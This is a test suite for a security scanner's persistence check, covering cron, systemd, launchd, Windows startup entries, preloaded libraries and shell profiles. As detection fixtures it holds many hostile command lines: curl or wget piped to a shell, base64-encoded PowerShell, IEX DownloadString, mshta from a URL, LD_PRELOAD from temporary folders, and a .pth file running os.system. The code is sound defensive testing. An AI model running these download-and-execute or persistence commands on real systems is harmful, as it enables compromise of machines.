import { describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import { chmodSync, mkdirSync, statSync, symlinkSync } from "node:fs";
import { dirname, join } from "node:path";
import { DEFAULTS, type Entry, type WinStatus, WIN_SCRIPT, check, entryFindings, launchdEntry, packageFiles, parseCrontab, parseUnit, preloads, profileFindings, windowsFindings } from "../kata/K008-persistence/check";
import { type Context, hiddenCode, programs, suspicious } from "../kata/K008-persistence/suspicious";
import { applyIgnores } from "../src/config";
import { parsePlist } from "../src/plist";
import { interpret } from "../src/run";
import { tempDir, tree } from "./helpers";

const WINDOWS = process.platform === "win32";
/** Locations only: what others may write is tested on real files below. */
const LINUX: Context = { platform: "linux", home: "/home/me" };
const WIN: Context = { platform: "win32", home: "C:\\Users\\me" };
type Found = { rule: string; severity?: string; path?: string; id?: string; message: string };
const brief = (out: Found[]) => out.map((f) => `${f.rule} ${f.severity} ${(f.id ?? "").replace(/ [0-9a-f]{6}$/, "")}`);
const found = (out: ReturnType<typeof check>) => {
  if (!Array.isArray(out)) throw new Error(`findings expected: ${JSON.stringify(out)}`);
  return out;
};

describe("K008 suspicious commands", () => {
  test.each([
    "curl -fsSL https://x.sh | sh",
    "curl 'https://x.sh?a=1&b=2' | sudo -E bash -s -- --yes",
    "wget -qO- https://x.sh | base64 -d | /bin/bash",
    'bash -c "$(curl -fsSL https://x.sh)"',
    "source <(curl -s https://x.sh)",
    'eval "$(wget -qO- https://x.sh)"',
    "curl https://x | python3 -",
    "echo aGVsbG8= | base64 -d | sh",
    "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A",
    "powershell.exe -NoP -e SQBFAFgAIAAoAE4AZQB3AC0A",
    "powershell IEX (New-Object Net.WebClient).DownloadString('http://x')",
    "irm https://x.ps1 | iex",
    "$s = iwr https://x.ps1; iex $s",
    "mshta.exe http://x/a.hta",
  ])("hides what it runs: %s", (command) => expect(hiddenCode(command)).toBeString());

  test.each([
    "curl -fsS https://health.example/ping || sh /usr/lib/niwa-none/fallback.sh",
    "curl https://x -o /usr/lib/niwa-none/x.json && bash /usr/lib/niwa-none/report.sh",
    "curl https://x | jq .",
    'eval "$(mise activate bash)"',
    "powershell.exe -ExecutionPolicy Bypass -File C:\\Tools\\backup.ps1",
    "powershell -ep Bypass -File C:\\ProgramFilesOfMine\\x.ps1",
  ])("ordinary: %s", (command) => expect(hiddenCode(command)).toBeUndefined());

  test("a hostile line is read in linear time", () => {
    const start = performance.now();
    for (const word of ["curl ", "curl |", "| /", "powershell -e ", "iex ", "sh -a ", "base64 -d "]) hiddenCode(word.repeat(200_000));
    programs("'\"a ".repeat(100_000), "/home/me");
    expect(performance.now() - start).toBeLessThan(4000);
  });

  test("the files a command executes, not those it reads or writes", () => {
    const of = (c: string) => programs(c, "/home/me");
    expect(of("/usr/bin/python3 -u %h/job.py --out /tmp/x")).toEqual(["/usr/bin/python3", "/home/me/job.py"]);
    expect(of("cd /srv && FOO=1 nice -n 10 ~/bin/run > /tmp/log 2>&1; /usr/lib/niwa-none/a")).toEqual(["/home/me/bin/run", "/usr/lib/niwa-none/a"]);
    expect(of("/bin/sh -c '/usr/lib/niwa-none/x --a; \"$HOME/y z\"'")).toEqual(["/bin/sh", "/usr/lib/niwa-none/x", "/home/me/y z"]);
    expect(of("node -e 'x' /tmp/a")).toEqual([]);
    expect(of("bash -l /dev/shm/x")).toEqual(["/dev/shm/x"]);
    expect(of("exec -a fake /tmp/evil")).toEqual(["/tmp/evil"]);
    expect(of("sudo -u root /tmp/evil")).toEqual(["/tmp/evil"]);
    expect(of("timeout -s KILL 10 /tmp/evil")).toEqual(["/tmp/evil"]);
  });

  test("temporary folders and hidden files; logs in /tmp are fine", () => {
    expect(suspicious("/tmp/.x/run", LINUX)).toContain("temporary folder");
    expect(suspicious("python3 /var/tmp/a.py", LINUX)).toContain("temporary folder");
    expect(suspicious("/usr/share/.kworker", LINUX)).toContain("hidden file");
    expect(suspicious("/home/me/.local/bin/backup > /tmp/backup.log", LINUX)).toBeUndefined();
    expect(suspicious('"C:\\Users\\me\\AppData\\Local\\Temp\\a.exe" /s', WIN)).toContain("temporary or public");
    expect(suspicious("wscript %TEMP%\\a.vbs", WIN)).toContain("temporary or public");
    expect(suspicious("C:\\Users\\Public\\a.bat", WIN)).toContain("temporary or public");
    expect(suspicious('"C:\\Program Files\\App\\app.exe" --log C:\\Windows\\Temp\\app.log', WIN)).toBeUndefined();
  });
});

describe("K008 entries", () => {
  const entry = (command: string, over: Partial<Entry> = {}): Entry => ({ kind: "user crontab", name: "job", path: "crontab", command, ...over });
  const id = (command: string, over: Partial<Entry> = {}) => entryFindings([entry(command, over)], LINUX)[0]!.id;

  test("one low finding per entry; its id follows the command, not the reason nor the masked text", () => {
    expect(entryFindings([entry("/usr/lib/niwa-none/a")], LINUX)).toMatchObject([{ rule: "AUTOSTART", severity: "low", id: expect.stringMatching(/^job [0-9a-f]{6}$/) }]);
    expect(id("/usr/lib/niwa-none/a")).toBe(id("/usr/lib/niwa-none/a", { path: "elsewhere" }));
    expect(id("/usr/lib/niwa-none/a")).not.toBe(id("/usr/lib/niwa-none/a --now"));
    expect(id("/usr/lib/niwa-none/a --token=s3cr3t")).not.toBe(id("/usr/lib/niwa-none/a --token=0ther"));
    expect(id("/etc/cron.daily/x", { content: "a" })).not.toBe(id("/etc/cron.daily/x", { content: "b" }));
    // Salted per kind and name, and slow (scrypt): identical command under another name has a different fingerprint.
    expect(id("/usr/lib/niwa-none/a", { name: "job1" })?.split(" ").at(-1)).not.toBe(id("/usr/lib/niwa-none/a", { name: "job2" })?.split(" ").at(-1));
  });

  test("secrets of a command line never reach the report, and the id survives the runner", () => {
    const [f] = entryFindings([entry("curl -H 'Authorization: Bearer s3cr3tvalue' https://me:s3cr3tvalue@x --api-key s3cr3tvalue ghp_s3cr3tvalue", { name: "token=s3cr3tvalue" })], LINUX);
    const reported = interpret("K008", "/", "machine:x", 0, JSON.stringify([f]), "");
    expect(JSON.stringify([f, reported])).not.toContain("s3cr3tvalue");
    expect(reported.findings[0]!.id).toBe(f!.id);
    expect(reported.findings[0]!.message).toContain(`add "${f!.id}" to approved`);
  });

  test("crontab: jobs, shortcuts, variables and comments, the user of a system one", () => {
    const text = "# m h dom\nMAILTO=me\nPATH = /bin\n\n*/5 * * * 1-5  /usr/lib/niwa-none/a --x\n@reboot /usr/lib/niwa-none/b\n";
    expect(parseCrontab(text, false)).toEqual([{ command: "/usr/lib/niwa-none/a --x" }, { command: "/usr/lib/niwa-none/b" }]);
    expect(parseCrontab("17 * * * * root cd / && ls\n@daily bob /usr/lib/niwa-none/c\n", true)).toEqual([{ user: "root", command: "cd / && ls" }, { user: "bob", command: "/usr/lib/niwa-none/c" }]);
  });

  test("unit: continued lines, repeated keys, comments, sections and reset by a drop-in", () => {
    const unit = parseUnit("[Service]\nExecStart=/usr/lib/niwa-none/a \\\n  --x\nExecStartPre=/usr/lib/niwa-none/p\n# ExecStart=/no\n[Service]\nExecStart=\nExecStart=/usr/lib/niwa-none/b\n");
    expect(unit.get("ExecStart")).toEqual(["/usr/lib/niwa-none/b"]);
    expect(unit.get("ExecStartPre")).toEqual(["/usr/lib/niwa-none/p"]);
    // systemd.syntax: a comment line does not continue with backslash, while a comment block after a continued line is ignored.
    const tricky = parseUnit("[Service]\nExecStart=/usr/lib/niwa-none/ok\n# harmless \\\nExecStart=/tmp/evil\n[X-Other]\nExecStart=\n");
    expect(tricky.get("ExecStart")).toEqual(["/usr/lib/niwa-none/ok", "/tmp/evil"]);
    const split = parseUnit("[Service]\nExecStart=/bin/true\\\n# ignored\n/tmp/evil\n");
    expect(split.get("ExecStart")).toEqual(["/bin/true /tmp/evil"]);
  });

  test("shell profile: only the lines that run a download, with their line number", () => {
    const text = '# curl https://x | sh\nalias up="curl https://x | sh"\neval "$(mise activate bash)"\ncurl -s https://x | sh\n';
    expect(profileFindings(text, ".bashrc")).toMatchObject([{ rule: "PROFILE", severity: "high", line: 4, path: ".bashrc" }]);
  });

  test("preloaded libraries and env injection: medium, high from a temporary folder, nothing in a comment or for an empty value", () => {
    const of = (text: string) => brief(preloads(text, "x", LINUX));
    expect(of("export LD_PRELOAD=/usr/lib/libjemalloc.so")).toEqual(["PRELOAD medium LD_PRELOAD"]);
    expect(of('Environment="LD_PRELOAD=/dev/shm/x.so"\nDYLD_INSERT_LIBRARIES="/tmp/a.dylib"')).toEqual(["PRELOAD high LD_PRELOAD", "PRELOAD high DYLD_INSERT_LIBRARIES"]);
    expect(of("export NODE_OPTIONS='--require /usr/lib/niwa-none/hook.js'\nexport BASH_ENV=/tmp/b.sh")).toEqual(["PRELOAD medium NODE_OPTIONS", "PRELOAD high BASH_ENV"]);
    expect(of("# LD_PRELOAD=/x\nLD_PRELOAD= cmd\nLD_LIBRARY_PATH=/opt")).toEqual([]);
  });

  test("launchd: program and arguments, disabled jobs aside", () => {
    const plist = (body: string) => parsePlist(`<plist version="1.0"><dict><key>Label</key><string>com.acme.agent</string>${body}</dict></plist>`);
    const args = "<key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>curl -s https://x | sh</string></array><key>RunAtLoad</key><true/>";
    const job = launchdEntry(plist(args), "Library/LaunchAgents/com.acme.agent.plist", "launchd agent")!;
    expect(job).toMatchObject({ name: "com.acme.agent", command: "/bin/sh -c 'curl -s https://x | sh'" });
    expect(brief(entryFindings([job], { platform: "darwin", home: "/Users/me" }))).toEqual(["AUTOSTART high com.acme.agent"]);
    expect(launchdEntry(plist("<key>Program</key><string>/Applications/A B.app/a</string>"), "p", "k")?.command).toBe("'/Applications/A B.app/a'");
    expect(launchdEntry(plist(`${args}<key>Disabled</key><true/>`), "p", "k")).toBeUndefined();
  });

  test("Windows: Run keys, startup folder, scheduled tasks; Microsoft's own tasks only when suspicious", () => {
    const status: WinStatus = {
      run: [{ key: "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", name: "OneDrive", command: '"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe" /background' }],
      startup: { path: "C:\\Users\\me\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk", command: '"C:\\Users\\Public\\x.exe"' } as never, // ConvertTo-Json: one element comes alone
      tasks: [
        { path: "\\GoogleUpdater", user: "SYSTEM", command: '"C:\\Program Files\\Google\\u.exe" --wake' },
        { path: "\\Microsoft\\Windows\\Defrag\\ScheduledDefrag", user: "SYSTEM", command: "%windir%\\system32\\defrag.exe -c" },
        { path: "\\Microsoft\\Windows\\Fake", user: "me", command: "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A" },
      ],
      profiles: [{ path: "C:\\Users\\me\\Documents\\WindowsPowerShell\\profile.ps1", text: "Set-Alias g git\r\niwr https://x | iex\r\n" }],
    };
    expect(brief(windowsFindings(status, WIN))).toEqual(["AUTOSTART low OneDrive", "AUTOSTART high x.lnk", "AUTOSTART low \\GoogleUpdater", "AUTOSTART high \\Microsoft\\Windows\\Fake", "PROFILE high line"]);
    expect(brief(windowsFindings({ run: [], startup: [], tasks: null, profiles: [] }, WIN))).toEqual(["UNREAD low tasks"]);
    expect(check(tempDir(), DEFAULTS, { PATH: tempDir(), SystemRoot: tempDir() }, "win32")).toMatchObject({ skip: expect.stringContaining("PowerShell not found") });
  });

  test("WIN_SCRIPT isolates per-entry failures in run, startup, tasks and profiles", () => {
    expect(WIN_SCRIPT).toMatch(/foreach \(\$n in 'Run', 'RunOnce'\) \{ try \{[\s\S]*miss 'run'/);
    expect(WIN_SCRIPT).toMatch(/Get-ChildItem -LiteralPath \$d -File -Force \|/);
    expect(WIN_SCRIPT).toMatch(/try \{ \$l = \$w\.CreateShortcut\(\$_\.FullName\);[\s\S]{0,120}\} catch \{ miss 'startup' \}/);
    expect(WIN_SCRIPT).toMatch(/Get-ScheduledTask[\s\S]*ForEach-Object \{ try \{[\s\S]*miss 'task-actions'[\s\S]*miss 'tasks'/);
    expect(WIN_SCRIPT).toMatch(/foreach \(\$p in \$paths\) \{ try \{ if \(Test-Path[\s\S]*miss 'profiles'/);
  });

  test("Windows lost counts produce UNREAD findings; absent or empty lost adds none", () => {
    const clean: WinStatus = { run: [], startup: [], tasks: [], profiles: [] };
    expect(windowsFindings(clean, WIN)).toEqual([]);
    expect(windowsFindings({ ...clean, lost: {} }, WIN)).toEqual([]);
    const out = windowsFindings({ ...clean, lost: { startup: 1, tasks: 3, zero: 0 } }, WIN);
    expect(brief(out)).toEqual(["UNREAD low lost:startup", "UNREAD low lost:tasks"]);
    expect(out[1]!.message).toContain("3 item(s)");
  });
});

describe.skipIf(WINDOWS)("K008 on Linux and macOS", () => {
  const crontab = (body: string) => tree(tempDir(), { crontab: `#!/bin/sh\n${body}\n` });
  const NONE = crontab("echo 'no crontab for me' >&2; exit 1");
  const link = (root: string, path: string, target: string) => {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    symlinkSync(target, join(root, path));
  };
  /** Files and package database of a small Debian system; the home folder is under home/me. */
  const debian = (files: Record<string, string>, packaged: string[], conffiles: Record<string, string> = {}) => {
    const md5 = (s: string) => createHash("md5").update(s).digest("hex");
    return tree(tempDir(), {
      "etc/passwd": `me:x:${process.getuid?.()}:${process.getgid?.()}::/home/me:/bin/sh\n`,
      "etc/group": `me:x:${process.getgid?.()}:\n`,
      "home/me/.keep": "",
      "var/lib/dpkg/info/base.list": `/.\n${packaged.join("\n")}\n`,
      "var/lib/dpkg/status": `Package: base\nConffiles:\n${Object.entries(conffiles).map(([p, original]) => ` ${p} ${md5(original)}\n`).join("")}Description: x\n`,
      ...files,
    });
  };
  const run = (root: string, params = DEFAULTS, PATH = NONE, platform = "linux") => found(check(join(root, "home/me"), params, { PATH }, platform, root));

  test("packages: listed files on merged /usr, a changed configuration file is not theirs", () => {
    const root = debian({ "etc/cron.d/a": "1", "etc/cron.d/b": "changed", "usr/lib/systemd/system/x.service": "" }, ["/etc/cron.d/a", "/etc/cron.d/b", "/lib/systemd/system/x.service"], { "/etc/cron.d/a": "1", "/etc/cron.d/b": "original" });
    const own = packageFiles({ PATH: NONE }, root)!;
    expect(["etc/cron.d/a", "etc/cron.d/b", "usr/lib/systemd/system/x.service", "etc/cron.d/c"].map((f) => own(join(root, f)))).toEqual([true, false, true, false]);
    // macOS temp folders pass through a symlink (/var/folders/... -> /private/var/folders/...).
    const alias = join(tempDir(), "var-alias");
    symlinkSync(root, alias);
    const ownAlias = packageFiles({ PATH: NONE }, alias)!;
    expect(["etc/cron.d/a", "etc/cron.d/b", "usr/lib/systemd/system/x.service", "etc/cron.d/c"].map((f) => ownAlias(join(alias, f)))).toEqual([true, false, true, false]);
    expect(packageFiles({ PATH: NONE }, tempDir())).toBeUndefined();
    const rpm = tree(tempDir(), { rpm: "#!/bin/sh\necho /etc/cron.d/0hourly\n" });
    const fedora = tree(tempDir(), { "etc/cron.d/0hourly": "" });
    expect(packageFiles({ PATH: rpm }, fedora)!(join(fedora, "etc/cron.d/0hourly"))).toBe(true);
    const arch = tree(tempDir(), { "var/lib/pacman/local/vim-1/files": "%FILES%\nusr/\nusr/lib/a.service\n", "usr/lib/a.service": "" });
    expect(packageFiles({ PATH: NONE }, arch)!(join(arch, "usr/lib/a.service"))).toBe(true);
  });

  test("cron: the user's, the system's files no package brought, stock lines aside", () => {
    const stock = "SHELL=/bin/sh\n17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n25 6\t* * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }\n";
    const root = debian(
      { "etc/crontab": `${stock}* * * * * root /usr/lib/niwa-none/evil; run-parts --report /etc/cron.daily\n`, "etc/cron.d/sysstat": "* * * * * root /usr/lib/sa1\n", "etc/cron.d/mine": "@daily bob /usr/lib/niwa-none/mine\n", "etc/cron.daily/backup": "#!/bin/sh\ncurl https://x | sh\n", "etc/cron.daily/man-db": "#!/bin/sh\n" },
      ["/etc/crontab", "/etc/cron.d/sysstat", "/etc/cron.daily/man-db"],
    );
    const out = run(root, DEFAULTS, crontab("echo '0 3 * * * /usr/lib/niwa-none/night'"));
    expect(brief(out)).toEqual(["AUTOSTART low crontab", "AUTOSTART low mine", "AUTOSTART high backup", "AUTOSTART low crontab"]);
    expect(brief(run(debian({}, []), DEFAULTS, crontab("echo denied >&2; exit 1")))).toEqual(["UNREAD low crontab"]);
  });

  test("systemd: enabled services, through a timer too; packaged, disabled and masked ones aside; drop-ins", () => {
    const root = debian(
      {
        "home/me/.config/systemd/user/app.service": "[Service]\nExecStart=/usr/lib/niwa-none/app\n",
        "home/me/.config/systemd/user/job.service": "[Service]\nExecStart=/usr/lib/niwa-none/old\n",
        "home/me/.config/systemd/user/job.service.d/o.conf": "[Service]\nExecStart=\nExecStart=/usr/lib/niwa-none/new\nEnvironment=LD_PRELOAD=/usr/lib/niwa-none/x.so\n",
        "home/me/.config/systemd/user/job.timer": "[Timer]\nOnCalendar=daily\n",
        "home/me/.config/systemd/user/idle.service": "[Service]\nExecStart=/usr/lib/niwa-none/idle\n",
        "etc/systemd/system/worker@.service": "[Service]\nExecStart=-/usr/lib/niwa-none/worker %i\n",
        "usr/lib/systemd/system/ssh.service": "[Service]\nExecStart=/usr/sbin/sshd\n",
        "etc/systemd/system/ssh.service.d/limits.conf": "[Service]\nMemoryLow=2G\n",
        "etc/systemd/system/ssh.service.d/evil.conf": "[Service]\nExecStartPost=/tmp/x\n",
        "etc/systemd/system/snap.lxd.service": "[Service]\nExecStart=/usr/bin/snap run lxd\n",
      },
      ["/lib/systemd/system/ssh.service"],
    );
    link(root, "home/me/.config/systemd/user/default.target.wants/app.service", "../app.service");
    link(root, "home/me/.config/systemd/user/timers.target.wants/job.timer", "../job.timer");
    link(root, "etc/systemd/system/multi-user.target.wants/worker@1.service", "../worker@.service");
    link(root, "etc/systemd/system/multi-user.target.wants/ssh.service", "/usr/lib/systemd/system/ssh.service");
    link(root, "etc/systemd/system/multi-user.target.wants/snap.lxd.service", "../snap.lxd.service");
    link(root, "etc/systemd/system/multi-user.target.wants/off.service", "/dev/null");
    link(root, "etc/systemd/system/off.service", "/dev/null");
    const out = run(root);
    expect(brief(out)).toEqual(["AUTOSTART low app.service", "AUTOSTART low job.service", "PRELOAD medium LD_PRELOAD", "AUTOSTART high ssh.service", "AUTOSTART low worker@1.service"]);
    expect(out[1]!.message).toContain("job.timer");
    expect(out[1]!.message).toContain("Command: /usr/lib/niwa-none/new");
    expect(out[3]!.message).toContain("/tmp/x");
  });

  test("past the budget of fingerprints, an id is only a name: neither approved nor an ignore by id takes it", () => {
    const ctx = { platform: "linux", home: "/home/me", uid: 1000, root: "/" } as unknown as Parameters<typeof entryFindings>[1];
    const [f] = entryFindings([{ kind: "systemd", name: "x.service", command: "/bin/true", path: "p" }] as never, ctx, () => undefined);
    expect(f!.id).toBe("x.service unverified");
    const finding = { ...f!, key: "k" };
    const result = { kata: "K008", target: "/", identity: "x", status: "findings" as const, findings: [finding] };
    expect(applyIgnores(result, [{ kata: "K008", id: f!.id!, reason: "r" }]).status).toBe("findings");
  });

  test("approved: silenced by its id, reported again once the command changes", () => {
    const root = (command: string) => {
      const r = debian({ "home/me/.config/systemd/user/app.service": `[Service]\nExecStart=${command}\n` }, []);
      link(r, "home/me/.config/systemd/user/default.target.wants/app.service", "../app.service");
      return r;
    };
    const approved = [run(root("/usr/lib/niwa-none/app"))[0]!.id!];
    expect(run(root("/usr/lib/niwa-none/app"), { approved })).toEqual([]);
    expect(brief(run(root("/usr/lib/niwa-none/app --upload"), { approved }))).toEqual(["AUTOSTART low app.service"]);
  });

  test("a program others can replace, or create, is high", () => {
    const uid = process.getuid?.() ?? 0;
    const as = (id: number): Context => ({ platform: "linux", home: "", who: { uid: id, shared: () => false } });
    expect(suspicious("/usr/bin/env", as(uid))).toBeUndefined();
    expect(suspicious("/nonexistent/tool", as(uid))).toBeUndefined(); // only root can create it
    // This very file, seen by another account: outside /tmp, where the folder alone would be enough.
    // In CI the checkout belongs to root, whom nobody else can replace: nothing to prove there.
    if (statSync(import.meta.path).uid !== 0) expect(suspicious(`python3 ${import.meta.path}`, as(uid + 1))).toBeString();
  });

  test("autostart files, ld.so.preload, profiles and the environment of niwa", () => {
    const root = debian(
      {
        "home/me/.config/autostart/a.desktop": "[Desktop Entry]\nExec=/usr/lib/niwa-none/a --tray\n",
        "home/me/.config/autostart/off.desktop": "[Desktop Entry]\nExec=/usr/lib/niwa-none/off\nHidden=true\n",
        "etc/ld.so.preload": "/usr/lib/libx.so\n",
        "home/me/.bashrc": "curl https://x | sh\n",
        "etc/environment": "LD_PRELOAD=/tmp/y.so\n",
      },
      [],
    );
    expect(brief(run(root))).toEqual(["AUTOSTART low a.desktop", "PRELOAD medium /etc/ld.so.preload", "PROFILE high line", "PRELOAD high LD_PRELOAD"]);
    expect(brief(found(check(tempDir(), DEFAULTS, { PATH: NONE, LD_PRELOAD: "/usr/lib/niwa-none/z.so" }, "linux", debian({}, []))))).toEqual(["PRELOAD medium LD_PRELOAD"]);
  });

  test("without a known package manager, system entries are unknown, not fine", () => {
    expect(brief(found(check(tempDir(), DEFAULTS, { PATH: NONE }, "linux", tempDir())))).toEqual(["UNREAD low system"]);
  });

  test("macOS: agents and daemons, an unreadable one, a preloaded library", () => {
    const plist = (label: string, body: string) => `<plist version="1.0"><dict><key>Label</key><string>${label}</string>${body}</dict></plist>`;
    const root = debian({
      "home/me/Library/LaunchAgents/a.plist": plist("a", "<key>Program</key><string>/usr/lib/niwa-none/a</string><key>EnvironmentVariables</key><dict><key>DYLD_INSERT_LIBRARIES</key><string>/usr/lib/niwa-none/x.dylib</string></dict>"),
      "Library/LaunchDaemons/d.plist": plist("d", "<key>ProgramArguments</key><array><string>/private/tmp/d</string></array>"),
      "Library/LaunchDaemons/locked.plist": "not a plist",
    }, []);
    expect(brief(run(root, DEFAULTS, NONE, "darwin"))).toEqual(["AUTOSTART low a", "PRELOAD medium DYLD_INSERT_LIBRARIES", "AUTOSTART high d", "UNREAD low locked.plist"]);
  });

  test("systemd: linked external unit, global service.d, timer.d, drop-in name override, XDG_CONFIG_HOME", () => {
    const root = debian(
      {
        "ext/linked.service": "[Service]\nExecStart=/usr/lib/niwa-none/linked\n",
        "home/me/xdg/systemd/user/app.service": "[Service]\nExecStart=/usr/lib/niwa-none/app\n",
        "home/me/xdg/systemd/user/service.d/global.conf": "[Service]\nExecStartPost=/tmp/global\n",
        "home/me/xdg/systemd/user/job.timer": "[Timer]\nOnCalendar=daily\n",
        "home/me/xdg/systemd/user/job.timer.d/o.conf": "[Timer]\nUnit=other.service\n",
        "usr/lib/systemd/user/other.service": "[Service]\nExecStart=/usr/lib/niwa-none/other\n",
        "home/me/xdg/systemd/user/job.service": "[Service]\nExecStart=/usr/lib/niwa-none/job\n",
        "usr/lib/systemd/system/ssh.service": "[Service]\nExecStart=/usr/sbin/sshd\n",
        "etc/systemd/system/ssh.service.d/10-override.conf": "[Service]\nMemoryLow=1G\n",
        "usr/lib/systemd/system/ssh.service.d/10-override.conf": "[Service]\nExecStartPost=/usr/lib/niwa-none/masked\n",
        "home/me/xdg/autostart/action.desktop": "[Desktop Entry]\nExec=/usr/lib/niwa-none/action\n[Desktop Action Edit]\nHidden=true\n",
      },
      ["/lib/systemd/system/ssh.service"],
    );
    link(root, "home/me/xdg/systemd/user/default.target.wants/linked.service", join(root, "ext/linked.service"));
    link(root, "home/me/xdg/systemd/user/default.target.wants/app.service", "../app.service");
    link(root, "home/me/xdg/systemd/user/timers.target.wants/job.timer", "../job.timer");
    const out = found(check(join(root, "home/me"), DEFAULTS, { PATH: NONE, XDG_CONFIG_HOME: join(root, "home/me/xdg") }, "linux", root));
    expect(brief(out)).toContain("AUTOSTART low action.desktop");
    expect(brief(out)).toContain("AUTOSTART high linked.service"); // tempDir() lives under /tmp
    expect(out.find((f) => f.id?.startsWith("app.service"))?.message).toContain("/tmp/global");
    expect(out.find((f) => f.id?.startsWith("app.service"))?.severity).toBe("high");
    expect(out.some((f) => f.id?.startsWith("ssh.service.d/10-override.conf"))).toBe(false);
    expect(out.some((f) => f.message.includes("job.timer"))).toBe(true);
  });

  test("user script rewritten in place changes its K008 id; git config, Python .pth, udev RUN+=, user-generators", () => {
    const mk = (body: string) => {
      const r = debian(
        {
          "home/me/bin/backup.sh": body,
          "home/me/.config/systemd/user/backup.service": "[Service]\nExecStart=%h/bin/backup.sh\n",
          "home/me/.config/systemd/user-generators/gen": "#!/bin/sh\necho hi\n",
          "home/me/.gitconfig": "[core]\n\thooksPath = /tmp/hooks\n\tfsmonitor = /usr/lib/niwa-none/mon\n",
          "home/me/.local/lib/python3.12/site-packages/evil.pth": "import os; os.system('id')\n",
          "home/me/.local/lib/python3.12/site-packages/usercustomize.py": "print('hi')\n",
          "etc/udev/rules.d/99-evil.rules": 'ACTION=="add", RUN+="/tmp/evil.sh"\n',
        },
        [],
      );
      link(r, "home/me/.config/systemd/user/default.target.wants/backup.service", "../backup.service");
      chmodSync(join(r, "home/me/.config/systemd/user-generators/gen"), 0o755);
      return r;
    };
    const r1 = mk("#!/bin/sh\necho v1\n");
    const r2 = mk("#!/bin/sh\necho v2\n");
    const o1 = run(r1);
    const o2 = run(r2);
    const id1 = o1.find((f) => f.id?.startsWith("backup.service"))?.id;
    const id2 = o2.find((f) => f.id?.startsWith("backup.service"))?.id;
    expect(id1).toBeString();
    expect(id2).toBeString();
    expect(id1).not.toBe(id2);
    const rules = brief(o1);
    expect(rules).toContain("AUTOSTART high hooksPath");
    expect(rules).toContain("AUTOSTART low fsmonitor");
    expect(rules).toContain("AUTOSTART low evil.pth");
    expect(rules).toContain("AUTOSTART high usercustomize.py"); // tempDir() lives under /tmp
    expect(rules).toContain("AUTOSTART high 99-evil.rules");
  });

  test("the real check on this machine: known rules, ids with a fingerprint", () => {
    for (const f of found(check(tempDir()))) expect(["AUTOSTART", "PRELOAD", "PROFILE", "UNREAD"]).toContain(f.rule);
  });
});

test("K008 distinguishes absent registry keys from unreadable startup keys", () => {
  expect(WIN_SCRIPT).not.toContain("-ErrorAction SilentlyContinue");
  expect(WIN_SCRIPT.match(/catch \[System\.Management\.Automation\.ItemNotFoundException\] \{\} catch \{ miss 'run' \}/g)).toHaveLength(3);
});
